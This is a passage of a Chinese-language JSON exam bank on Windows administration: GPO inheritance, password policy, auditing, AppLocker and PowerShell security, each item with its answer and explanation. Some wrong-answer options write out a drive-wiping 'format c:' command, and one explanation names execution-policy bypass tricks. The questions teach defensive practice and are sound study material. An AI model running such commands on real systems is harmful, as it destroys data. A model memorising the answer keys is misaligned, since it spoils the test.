            "content": "(A) 正確，精闢說明存取方向與信任方向之反向關係。(B) 雙向信任會給予對等互通權限。(C)(D) 非技術解法。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在與合作周邊單位建立特定資料交換時，嚴格採行單向最小權限樹系信任。"
          }
        ]
      }
    },
    {
      "id": 121,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 群組原則管理",
      "stem": "Windows 群組原則物件（GPO）在用戶端電腦開機或使用者登入時的「標準套用與繼承順序（LSDOU）」為下列何者？",
      "options": [
        {
          "label": "A",
          "text": "本機原則 (Local) -> 站台 (Site) -> 網域 (Domain) -> 組織單位 (OU)"
        },
        {
          "label": "B",
          "text": "組織單位 (OU) -> 網域 (Domain) -> 站台 (Site) -> 本機原則 (Local)"
        },
        {
          "label": "C",
          "text": "網域 (Domain) -> 本機原則 (Local) -> 組織單位 (OU) -> 站台 (Site)"
        },
        {
          "label": "D",
          "text": "隨機隨機套用，沒有固定順序"
        }
      ],
      "answer": "A",
      "analysis": "GPO 繼承順序口訣：L-S-D-OU (Local, Site, Domain, Organizational Unit)。後套用的原則優先度高於先套用的原則（後發制人），故在子 OU 上的設定預設會覆蓋 Domain 層級的衝突設定。",
      "detailedExplanation": {
        "keyConcept": "GPO LSDOU 繼承與套用順序規則",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "若存在多層巢狀 OU，則由最上層父 OU 逐層向下套用至最底層子 OU，底層 OU 擁有最終原則決定權（除非父層設定了強制執行）。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，LSDOU。(B) 順序完全顛倒。(C)(D) 與 GPO 引擎底層運作不符。"
          },
          {
            "title": "集保實務連結",
            "content": "集保透過 LSDOU 結構化設計 OU 階層，讓全域共用原則（如密碼長度）在 Domain 套用，部門客製原則在子 OU 生效。"
          }
        ]
      }
    },
    {
      "id": 122,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 群組原則管理",
      "stem": "在 GPO 繼承規則中，若網域層級的資安原則管理者設定了「強制執行 (Enforced，舊稱 No Override)」，對於下方子 OU 設定了「封鎖繼承 (Block Inheritance)」的情況，下列何者生效？",
      "options": [
        {
          "label": "A",
          "text": "「強制執行 (Enforced)」具備最高優先權，會直接穿越並覆蓋子 OU 的「封鎖繼承」，確保全域資安原則強制生效"
        },
        {
          "label": "B",
          "text": "「封鎖繼承」獲勝，該 GPO 完全不會套用到子 OU"
        },
        {
          "label": "C",
          "text": "整台電腦直接藍屏當機 (BSOD)"
        },
        {
          "label": "D",
          "text": "兩者衝突互相抵消，恢復為無任何原則狀態"
        }
      ],
      "answer": "A",
      "analysis": "Enforced 的設計初衷就是確保最高管理階層的關鍵資安防線（如防毒軟體、全磁碟加密、密碼原則）不會被基層子 OU 管理員私自封鎖繞過。",
      "detailedExplanation": {
        "keyConcept": "GPO Enforced vs Block Inheritance 優先權決策",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "規則鐵律：Enforced 優先度絕對大於 Block Inheritance。即使子 OU 勾選了封鎖繼承，父層標註 Enforced 的 GPO 仍會強制穿透套用。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，Enforced 具絕對穿透力。(B) 錯誤。(C)(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保資訊處對全公司統一安全基準（如停用 USB 寫入、啟用 EDR Agent）設定 Enforced，防止特定部門未經核可私設豁免。"
          }
        ]
      }
    },
    {
      "id": 123,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 群組原則管理",
      "stem": "當需要讓特定 GPO 僅套用至安裝了 64 位元 Windows 11 且實體記憶體大於 16GB 的特定硬體端點主機時，管理員最適合利用哪一項進階進階篩選技術？",
      "options": [
        {
          "label": "A",
          "text": "WMI 篩選器 (WMI Filters)"
        },
        {
          "label": "B",
          "text": "安全性篩選 (Security Filtering)"
        },
        {
          "label": "C",
          "text": "封鎖繼承"
        },
        {
          "label": "D",
          "text": "將電腦搬移到資源回收筒"
        }
      ],
      "answer": "A",
      "analysis": "WMI 篩選器使用類 WQL 語法（例如 `SELECT * FROM Win32_OperatingSystem WHERE Version LIKE '10.0.22%'`），讓 GPO 在用戶端主機透過查詢硬體或 OS 屬性動態評估是否套用。",
      "detailedExplanation": {
        "keyConcept": "GPO WMI 篩選器動態條件評估",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "安全性篩選（Security Filtering）針對「帳號或安全性群組」；WMI 篩選器則針對「作業系統版本、架構、硬體規格與裝置屬性」。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，WMI 篩選器專門處理硬體與作業系統屬性。(B) 針對使用者/群組權限。(C) 阻斷上方繼承。(D) 破壞物件。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在推動 Windows 11 OA 端點升級專案時，利用 WMI 篩選器精準向相容規格硬體派送升級設定。"
          }
        ]
      }
    },
    {
      "id": 124,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 群組原則管理",
      "stem": "在一般 Windows 網域環境中，已加入網域的 OA 工作站電腦，預設在背景自動向網域控制站刷新並套用最新 GPO 的週期頻率通常為何？",
      "options": [
        {
          "label": "A",
          "text": "每 90 分鐘刷新一次，並隨機附加 0 到 30 分鐘的時間差（Jitter / Random Offset）"
        },
        {
          "label": "B",
          "text": "每 1 秒鐘刷新一次"
        },
        {
          "label": "C",
          "text": "每年僅刷新一次"
        },
        {
          "label": "D",
          "text": "完全不刷新，必須手動重灌電腦"
        }
      ],
      "answer": "A",
      "analysis": "工作站預設為 90 分鐘 + 隨機 0-30 分鐘漂移（網域控制站 DC 則為每 5 分鐘刷新一次）。隨機時間差是為了防止數千台電腦在同一瞬間向 DC 索取原則導致伺服器網路壅塞崩潰。",
      "detailedExplanation": {
        "keyConcept": "GPO 背景刷新週期與時間漂移機制",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "若維運人員需要立即強制端點刷新 GPO，可在端點命令列執行 `gpupdate /force`。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，90 分鐘 + 0-30 分鐘 Jitter。(B) 頻率過高會癱瘓網路。(C)(D) 與實際機制嚴重不符。"
          },
          {
            "title": "集保實務連結",
            "content": "集保管理數百台辦公電腦，了解 GPO 刷新間隔有助於準確評估資安策略下發的全網覆蓋收斂時間。"
          }
        ]
      }
    },
    {
      "id": 125,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 密碼原則加固",
      "stem": "微軟自 Windows Server 2008 起支援「更細緻的密碼原則 (Fine-Grained Password Policies, FGPP / Password Settings Object, PSO)」，其解決了傳統網域密碼原則的哪一項限制？",
      "options": [
        {
          "label": "A",
          "text": "傳統架構下每個網域只能在 Default Domain Policy 定義單一組密碼長度與複雜度；FGPP 允許針對不同使用者或群組（如高階主管、特權管理員、一般同仁）指派不同嚴格度的密碼規則"
        },
        {
          "label": "B",
          "text": "允許密碼長度設定為負數"
        },
        {
          "label": "C",
          "text": "讓密碼可以在全公司大門口跑馬燈顯示"
        },
        {
          "label": "D",
          "text": "禁止所有員工變更密碼"
        }
      ],
      "answer": "A",
      "analysis": "過去網域密碼原則繫於網域根節點，無法對不同安全需求的帳號分級管制。FGPP 透過 PSO 物件直接綁定特定安全性群組，實現特權管理員（如需 16 碼以上）與一般同仁之分級管控。",
      "detailedExplanation": {
        "keyConcept": "更細緻的密碼原則 (FGPP / PSO) 架構",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "PSO 優先級由其 `msDS-PasswordSettingsPrecedence` 屬性決定，數值越小優先級越高。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，支援同網域內多重差異化密碼長度與鎖定策略。(B)(C)(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保針對具備高特權之核心管理帳號群組，指派高優先級 PSO，強制落實 16 碼以上且短輪替週期之法規要求。"
          }
        ]
      }
    },
    {
      "id": 126,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 安全稽核設定",
      "stem": "為有效監控潛在的勒索軟體橫向移動與特權提權，維運人員應在 GPO 的「進階稽核原則設定 (Advanced Audit Policy Configuration)」中，至少啟用下列哪一項關鍵子類別？",
      "options": [
        {
          "label": "A",
          "text": "稽核行程建立 (Audit Process Creation，並勾選納入命令行參數)"
        },
        {
          "label": "B",
          "text": "停用所有安全性稽核"
        },
        {
          "label": "C",
          "text": "僅稽核印表機開關機次數"
        },
        {
          "label": "D",
          "text": "稽核螢幕亮度調亮次數"
        }
      ],
      "answer": "A",
      "analysis": "開啟行程建立稽核（Event ID 4688）並結合 GPO 的「在行程建立事件中納入命令列（Include command line in process creation events）」，能完整還原攻擊者執行的每一行 CMD/PowerShell 參數。",
      "detailedExplanation": {
        "keyConcept": "Windows 進階稽核原則配置最佳實踐",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "這項設定是 SOC 分析師與 EDR 最關鍵的資訊來源，若未開啟，日誌中將僅有程式名稱而無具體引數與參數細節。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，行程建立與命令列記錄是防禦金律。(B) 盲目遮眼行為。(C)(D) 無資安鑑識價值。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所之標準 GPO 安全基線強制啟用進階稽核，確保所有命令列操作均有跡可循。"
          }
        ]
      }
    },
    {
      "id": 127,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 軟體限制 (AppLocker)",
      "stem": "在網域中透過 GPO 派送 Windows AppLocker 原則時，用戶端電腦必須確保下列哪一項 Windows 核心服務處於「自動啟動 (Automatic)」狀態，AppLocker 規則才能真正生效攔阻未授權程式？",
      "options": [
        {
          "label": "A",
          "text": "Application Identity 服務 (AppIDSvc)"
        },
        {
          "label": "B",
          "text": "Windows 遊戲列服務 (XboxGipSvc)"
        },
        {
          "label": "C",
          "text": "藍牙音訊閘道服務"
        },
        {
          "label": "D",
          "text": "佈景主題服務 (Themes)"
        }
      ],
      "answer": "A",
      "analysis": "Application Identity 服務負責確認二進位程式的發行者數位簽章、雜湊值與檔案屬性，若此服務未啟動，AppLocker 規則將完全無法運作！",
      "detailedExplanation": {
        "keyConcept": "AppLocker 與 Application Identity (AppIDSvc) 相依性",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "在 GPO 部署 AppLocker 時，標準作業流程必須同時在「系統服務」原則中將 AppIDSvc 設為「自動啟動」。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，AppIDSvc 是 AppLocker 生效的必要核心服務。(B)(C)(D) 與應用程式驗證無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在配置 OA 端點 AppLocker GPO 時，將 AppIDSvc 服務常駐列為檢核基準項目。"
          }
        ]
      }
    },
    {
      "id": 128,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 排查工具",
      "stem": "維運人員在受影響的用戶端個人電腦上排查特定 GPO 原則為何沒有生效時，最常使用下列哪一個內建命令列工具來產生包含 GPO 優先權評估與最終生效結果的詳細 HTML 報告？",
      "options": [
        {
          "label": "A",
          "text": "gpresult /h C:\\report.html"
        },
        {
          "label": "B",
          "text": "format c:"
        },
        {
          "label": "C",
          "text": "ping -t localhost"
        },
        {
          "label": "D",
          "text": "taskkill /f /im explorer.exe"
        }
      ],
      "answer": "A",
      "analysis": "`gpresult /h` (原則結果組 Resultant Set of Policy, RSoP) 能精準列出電腦原則與使用者原則套用了哪些 GPO、哪些 GPO 被拒絕（Denied）或過濾，是 GPO 疑難排解的神器。",
      "detailedExplanation": {
        "keyConcept": "gpresult /h 原則結果組分析技術",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "報告詳細標明每個安全設定的「入選 GPO (Winning GPO)」，幫助工程師秒級找出是被哪一個子 OU 或父層 GPO 覆蓋。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，標準產生 HTML 診斷報告命令。(B) 格式化硬碟。(C) 網路連線測試。(D) 強制殺死桌面行程。"
          },
          {
            "title": "集保實務連結",
            "content": "集保 OA 桌面工程師處理端點原則衝突時，首選手法即為產出 gpresult 報告進行跨策略比對。"
          }
        ]
      }
    },
    {
      "id": 129,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 儲存與複寫 (SYSVOL)",
      "stem": "Active Directory 網域控制站之間負責存放 GPO 腳本、原則範本（GPT）並在所有 DC 之間同步複寫的共用資料夾名稱與底層現代複寫協定為何？",
      "options": [
        {
          "label": "A",
          "text": "SYSVOL 資料夾；底層採用分散式檔案系統複寫 (DFSR, Distributed File System Replication)"
        },
        {
          "label": "B",
          "text": "TEMP 資料夾；底層採用 FTP"
        },
        {
          "label": "C",
          "text": "WINDOWS 資料夾；底層採用藍牙"
        },
        {
          "label": "D",
          "text": "Program Files；底層採用 HTTP"
        }
      ],
      "answer": "A",
      "analysis": "SYSVOL 是 DC 上供全體網域主機讀取 GPO 的特殊共享資料夾。現代 Windows Server 已淘汰過時且易損毀的 FRS 協定，全面升級為高效穩定的 DFSR。",
      "detailedExplanation": {
        "keyConcept": "SYSVOL 資料夾與 DFSR 複寫機制",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "若 DFSR 發生複寫阻塞，會導致不同 DC 間的 GPO 版本號碼不同步，出現用戶端套用原則不一致的現象。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，SYSVOL 搭配 DFSR。(B)(C)(D) 均不符合 AD 架構規範。"
          },
          {
            "title": "集保實務連結",
            "content": "集保維運團隊定期透過 PowerShell 檢查全體網域控制站之 SYSVOL DFSR 複寫健康狀態。"
          }
        ]
      }
    },
    {
      "id": 130,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 備份與災難復原",
      "stem": "資安最佳實踐強烈建議在修改關鍵 GPO 原則之前必須落實備份。管理員在「群組原則管理主控台 (GPMC)」中最正規且原生的備份方式為？",
      "options": [
        {
          "label": "A",
          "text": "在 GPMC 主控台中右鍵點選特定 GPO 或「群組原則物件」容器，選擇「全部備份 (Back Up All)」或「備份 (Back Up)」，將完整中繼資料與設定匯出至受保護之安全目錄"
        },
        {
          "label": "B",
          "text": "用手機拍下螢幕設定照片"
        },
        {
          "label": "C",
          "text": "將 GPO 內容手抄在便條紙上貼在螢幕旁邊"
        },
        {
          "label": "D",
          "text": "將伺服器硬碟取出浸泡在水中保存"
        }
      ],
      "answer": "A",
      "analysis": "GPMC 提供原生的 XML/GUID 結構化備份，未來若因誤操作或惡意竄改導致全域原則崩潰，可在數秒內點選「還原 (Restore)」精準復原至歷史基準版本。",
      "detailedExplanation": {
        "keyConcept": "GPMC 原生 GPO 備份與版本復原",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "搭配進階群組原則管理 (AGPM, Advanced Group Policy Management)，還可實現 GPO 簽入/簽出、版本比對與審批流程。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，官方標準結構化備份機制。(B)(C)(D) 完全不具備災難還原能力。"
          },
          {
            "title": "集保實務連結",
            "content": "集保資安管理規範要求在任何全網 GPO 變更前必須執行自動化 GPMC 備份，並留存變更審批工單。"
          }
        ]
      }
    },
    {
      "id": 131,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "PowerShell 自動化",
      "stem": "在 PowerShell 中，欲批次查詢 Active Directory 網域中所有「帳號已遭停用 (Enabled -eq $False)」的使用者帳號清單，標準且高效的 Cmdlet 指令為何？",
      "options": [
        {
          "label": "A",
          "text": "Get-ADUser -Filter {Enabled -eq $False} -Properties Description, LastLogonDate"
        },
        {
          "label": "B",
          "text": "dir c:\\ /s"
        },
        {
          "label": "C",
          "text": "format c:"
        },
        {
          "label": "D",
          "text": "shutdown /s /t 0"
        }
      ],
      "answer": "A",
      "analysis": "`Get-ADUser` 是 Active Directory 模組的核心指令，搭配 `-Filter` 參數在伺服器端高效過濾已停用帳戶，避免在客戶端拉取全網域巨量資料後才篩選。",
      "detailedExplanation": {
        "keyConcept": "PowerShell Active Directory 模組查詢實務",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "定期盤點已停用帳號並移出敏感群組或移至特定隔離 OU，是防範「幽靈特權帳號」被重新啟用的必要工作。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，標準 AD 篩選語法。(B) 本機目錄列出。(C) 格式化。(D) 關機指令。"
          },
          {
            "title": "集保實務連結",
            "content": "集保資安自動化腳本每日排程執行 Get-ADUser，比對人資離職名冊並產出帳號治理稽核報表。"
          }
        ]
      }
    },
    {
      "id": 132,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "PowerShell Pipeline 機制",
      "stem": "PowerShell 最具革命性且與傳統 Linux Bash 或 Windows CMD 文字串流最大的本質差異在於其管線（Pipeline `|`）傳遞的內容為何？",
      "options": [
        {
          "label": "A",
          "text": "強型別的「物件（Objects）」，包含豐富的屬性（Properties）與方法（Methods），而非單純無結構的純文字字串"
        },
        {
          "label": "B",
          "text": "純粹只有 ASCII 字母與數字的未加工文字"
        },
        {
          "label": "C",
          "text": "實體的硬體電線訊號"
        },
        {
          "label": "D",
          "text": "高壓縮比的 MP3 語音檔案"
        }
      ],
      "answer": "A",
      "analysis": "傳統 Shell 管線傳遞的是純文字，需透過複雜的 awk/sed/grep 切割欄位；PowerShell 管線傳遞的是 .NET 物件，使用者可直接點出屬性（如 `$proc.CPU` 或 `Select-Object -ExpandProperty Name`），大幅提升自動化穩定性。",
      "detailedExplanation": {
        "keyConcept": "PowerShell 物件導向管線 (Object Pipeline)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "物件管線使自動化腳本不再因軟體版本輸出格式微調或空格數量改變而崩潰，是企業級維運不可或缺的基石。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，傳遞強型別 .NET 物件。(B) 傳統文字管線特性。(C)(D) 與軟體架構無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保維運團隊撰寫自動化腳本時，充分運用物件屬性篩選，建立穩健的端點監控流程。"
          }
        ]
      }
    },
    {
      "id": 133,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "PowerShell 安全 (執行原則)",
      "stem": "關於 PowerShell 的「執行原則（Execution Policy，如 Restricted, RemoteSigned, AllSigned, Bypass）」，下列資安認知何者最正確？",
      "options": [
        {
          "label": "A",
          "text": "執行原則是一道防範使用者「無意中誤點誤執行」未信任腳本的安全防護網，但它並非設計用來防禦具備本機管理員權限惡意攻擊者的絕對安全邊界（Security Boundary）"
        },
        {
          "label": "B",
          "text": "執行原則是微軟設計的絕對防彈安全邊界，任何人哪怕是系統核心也絕對無法繞過"
        },
        {
          "label": "C",
          "text": "只要將執行原則設為 Restricted，電腦就永遠不會受到任何病毒感染"
        },
        {
          "label": "D",
          "text": "執行原則只能在蘋果電腦 Mac 上設定，Windows 無法使用"
        }
      ],
      "answer": "A",
      "analysis": "微軟官方明確公告：PowerShell ExecutionPolicy 不是安全性界限。攻擊者有數十種方式（例如 `powershell -ExecutionPolicy Bypass` 或讀取腳本內容直接送入 `Invoke-Expression`）繞過執行原則。",
      "detailedExplanation": {
        "keyConcept": "PowerShell Execution Policy 本質定位與限制",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "真正能防禦攻擊者濫用 PowerShell 的硬核防護是：WDAC 應用程式控制、AppLocker、Constrained Language Mode (受限語言模式) 與 Script Block Logging。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，防君子不防小人之防護網。(B) 錯誤，極易繞過。(C)(D) 嚴重背離資安常識。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在 OA 環境除設定 GPO 執行原則外，更進一步啟用語言限制模式 (CLM)，強化對抗無檔案攻擊。"
          }
        ]
      }
    },
    {
      "id": 134,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "PowerShell 安全 (語言模式)",
      "stem": "當 Windows 端點啟用了「受限語言模式 (Constrained Language Mode, CLM)」時，下列何種 PowerShell 特性會被系統嚴格封鎖，從而阻斷絕大部分滲透測試工具與惡意無檔案木馬？",
      "options": [
        {
          "label": "A",
          "text": "封鎖調用任意 .NET API、禁止直接反射載入記憶體 (Reflection)、禁止調用 Win32 API 與 Add-Type 自訂 C# 程式碼"
        },
        {
          "label": "B",
          "text": "封鎖滑鼠左鍵點擊"
        },
        {
          "label": "C",
          "text": "封鎖螢幕顯示文字功能"
        },
        {
          "label": "D",
          "text": "封鎖電腦喇叭發出聲音"
        }
      ],
      "answer": "A",
      "analysis": "CLM 將 PowerShell 降級為僅能執行基本系統命令與受信任模組，徹底封殺了 Mimikatz、PowerSploit 等仰賴 .NET 反射與直接呼叫 Windows 核心記憶體 API 的攻擊腳本。",
      "detailedExplanation": {
        "keyConcept": "PowerShell Constrained Language Mode (CLM) 防禦深度",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "當端點啟用 WDAC 或 AppLocker 原則時，系統會自動將非白名單環境中的 PowerShell 降級至 CLM，達成無懈可擊的端點加固。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，封殺 .NET 反射與 Win32 API 任意呼叫。(B)(C)(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所對一般辦公同仁的 OA 電腦強制透過環境變數或 WDAC 鎖定在 CLM 模式，阻斷攻擊工具鏈。"
          }
        ]
      }
    },
    {
      "id": 135,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "PowerShell 遠端管理 (PSRemoting)",
      "stem": "使用 PowerShell 遠端管理多台伺服器時，`Enter-PSSession` 與 `Invoke-Command` 這兩個常見 Cmdlet 的主要使用情境區別為何？",
      "options": [
        {
          "label": "A",
          "text": "`Enter-PSSession` 用於建立「一對一（1:1）」的互動式遠端指令列工作階段；`Invoke-Command` 專為「一對多（1:Many）」平行向數十甚至數百台遠端主機同時派送腳本區塊執行"
        },
        {
          "label": "B",
          "text": "`Enter-PSSession` 會自動將伺服器格式化；`Invoke-Command` 會關閉螢幕"
        },
        {
          "label": "C",
          "text": "兩者完全沒有任何功能差異"
        },
        {
          "label": "D",
          "text": "`Invoke-Command` 只能在離線單機上執行，無法連網"
        }
      ],
      "answer": "A",
      "analysis": "`Enter-PSSession` 類似 SSH 互動登入單一伺服器排查故障；`Invoke-Command -ComputerName (Get-Content servers.txt)` 則能利用執行緒集區同時平行向數百台伺服器下發維運指令並收斂物件結果。",
      "detailedExplanation": {
        "keyConcept": "PowerShell Remoting (WinRM) 核心命令分工",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "兩者均基於 WinRM (WS-Management) 通訊協定，傳輸層自動採用 Kerberos 或 SSL 加密，提供安全高效的遠端維運能力。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，1:1 互動式 vs 1:N 平行派送。(B)(C)(D) 錯誤。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在執行跨數十台 Windows 伺服器之安全性檢查時，以 Invoke-Command 在數秒內快速彙整全網合規現狀。"
          }
        ]
      }
    },
    {
      "id": 136,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "PowerShell 事件排查 (WinEvent)",
      "stem": "在調查 Windows 安全日誌時，相較於舊版的 `Get-EventLog`，微軟強烈推薦使用 `Get-WinEvent`，其最顯著的技術優勢在於？",
      "options": [
        {
          "label": "A",
          "text": "支援讀取現代 Windows 事件日誌架構（.evtx 格式）、支援過濾 Applications and Services Logs（如 TaskScheduler, PowerShell, Sysmon），且能使用高效率的 FilterHashtable 或 XML XPath 語法在伺服器端高速過濾"
        },
        {
          "label": "B",
          "text": "速度慢 1000 倍以避免 CPU 過熱"
        },
        {
          "label": "C",
          "text": "只能在沒有任何硬碟的虛擬機器上執行"
        },
        {
          "label": "D",
          "text": "自動將所有日誌轉成日文字體"
        }
      ],
      "answer": "A",
      "analysis": "`Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624}` 在日誌提供者端即完成過濾，效能比拉取全部日誌後再用 Where-Object 篩選快上數十倍至數百倍，且能讀取傳統日誌看不到的專業日誌頻道。",
      "detailedExplanation": {
        "keyConcept": "Get-WinEvent 與 FilterHashtable 高速查詢技巧",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "面對動輒數十 GB 的 Security.evtx 檔案，熟練撰寫 FilterHashtable 是資安人員實施快速事件鑑識的基本功。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，支援 .evtx、專業頻道與伺服器端高速篩選。(B)(C)(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保資安專員在應變實務中撰寫以 FilterHashtable 驅動之 PowerShell 腳本，秒級定位異常登入紀錄。"
          }
        ]
      }
    },
    {
      "id": 137,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "PowerShell 特權控制 (JEA)",
      "stem": "微軟提供的「Just Enough Administration (JEA)」技術，其允許企業實施極致的以角色為基礎的委派控制，其運作方式為何？",
      "options": [
        {
          "label": "A",
          "text": "利用 PowerShell 遠端連線端點，限制特定受委派操作員僅能執行特定的少數 Cmdlet、甚至限制僅能輸入特定參數，並由系統背景專屬的高特權虛擬帳戶代理執行，操作者本人完全不需具備伺服器管理員權限"
        },
        {
          "label": "B",
          "text": "讓所有員工在連線時自動獲得全域管理員密碼"
        },
        {
          "label": "C",
          "text": "要求工程師在每次輸入指令前背誦圓周率後五十位數"
        },
        {
          "label": "D",
          "text": "完全停用所有網路連線通道"
        }
      ],
      "answer": "A",
      "analysis": "JEA 解決了傳統「賦予員工本機 Administrator 才能重新啟動特定服務」的權限過大痛點。透過 JEA 端點設定檔 (.pssc) 與角色能力檔 (.psrc)，實現無管理員權限的精準安全委派。",
      "detailedExplanation": {
        "keyConcept": "Just Enough Administration (JEA) 最小權限架構",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "JEA 同時自動開啟 PowerShell 完整文字記錄 (Transcription)，每一位操作員輸入的指令均無法竄改地被稽核留痕。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，以白名單 Cmdlet 與虛擬特權帳號代理執行。(B)(C)(D) 與技術定義相反。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在委外協力廠商或一線服務台進行常規重啟服務等維運作業時，全面採用 JEA 端點隔離特權。"
          }
        ]
      }
    },
    {
      "id": 138,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "PowerShell 性能檢測",
      "stem": "在 PowerShell 腳本開發與自動化維運中，若欲精確測量某一特定命令區塊或查詢邏輯所消耗的執行時間（毫秒數），標準的測量 Cmdlet 為？",
      "options": [
        {
          "label": "A",
          "text": "Measure-Command { <代碼區塊> }"
        },
        {
          "label": "B",
          "text": "Stop-Computer"
        },
        {
          "label": "C",
          "text": "Clear-History"
        },
        {
          "label": "D",
          "text": "Get-Date -Format 'yyyy'"
        }
      ],
      "answer": "A",
      "analysis": "`Measure-Command` 會執行傳入的 ScriptBlock 並返回一個 TimeSpan 物件（精確包含 Days, Hours, Minutes, Seconds, Milliseconds, Ticks），是評估腳本效率的最佳工具。",
      "detailedExplanation": {
        "keyConcept": "Measure-Command 效能剖析技術",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "維運人員常利用此指令比對不同過濾方式（如 FilterHashtable vs Where-Object）之時間差異，藉以最佳化生產環境監控腳本。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，標準效能量測指令。(B) 關機。(C) 清除歷程。(D) 取得年份字串。"
          },
          {
            "title": "集保實務連結",
            "content": "集保自動化排程腳本在上線前均透過 Measure-Command 進行壓力與耗時測試，確保不干擾核心業務。"
          }
        ]
      }
    },
    {
      "id": 139,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "PowerShell 網路連線診斷",
      "stem": "在 Windows 10/11 與 Windows Server 中，微軟官方用以取代傳統 ping 與 telnet 進行 TCP 通訊埠連通性測試與路由追蹤的現代強大 Cmdlet 為何？",
      "options": [
        {
          "label": "A",
          "text": "Test-NetConnection (或別名 tnc)"
        },
        {
          "label": "B",
          "text": "Get-Process"
        },
        {
          "label": "C",
          "text": "Restart-Service"
        },
        {
          "label": "D",
          "text": "New-Item"
        }
      ],
      "answer": "A",
      "analysis": "`Test-NetConnection -ComputerName 192.168.1.10 -Port 445` 可直接檢測特定主機之 TCP 445 埠是否開放（TcpTestSucceeded: True/False），且內建路由追蹤與 DNS 解析驗證。",
      "detailedExplanation": {
        "keyConcept": "Test-NetConnection (TNC) 網路排查利器",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "在不允許安裝第三方 PuTTY/Telnet 的受限金融伺服器上，TNC 是診斷防火牆規則與埠阻斷的最權威原生工具。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，Test-NetConnection。(B) 行程清單。(C) 服務重啟。(D) 建立檔案。"
          },
          {
            "title": "集保實務連結",
            "content": "集保 OA 與伺服器連線問題排查標準規範中，以 Test-NetConnection 作為防火牆開通驗證的標準回報數據。"
          }
        ]
      }
    },
    {
      "id": 140,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "PowerShell 數位簽章保護",
      "stem": "在企業環境中，當 PowerShell 執行原則設定為 `AllSigned` 時，腳本檔案必須具備何種條件才能在端點正常執行？",
      "options": [
        {
          "label": "A",
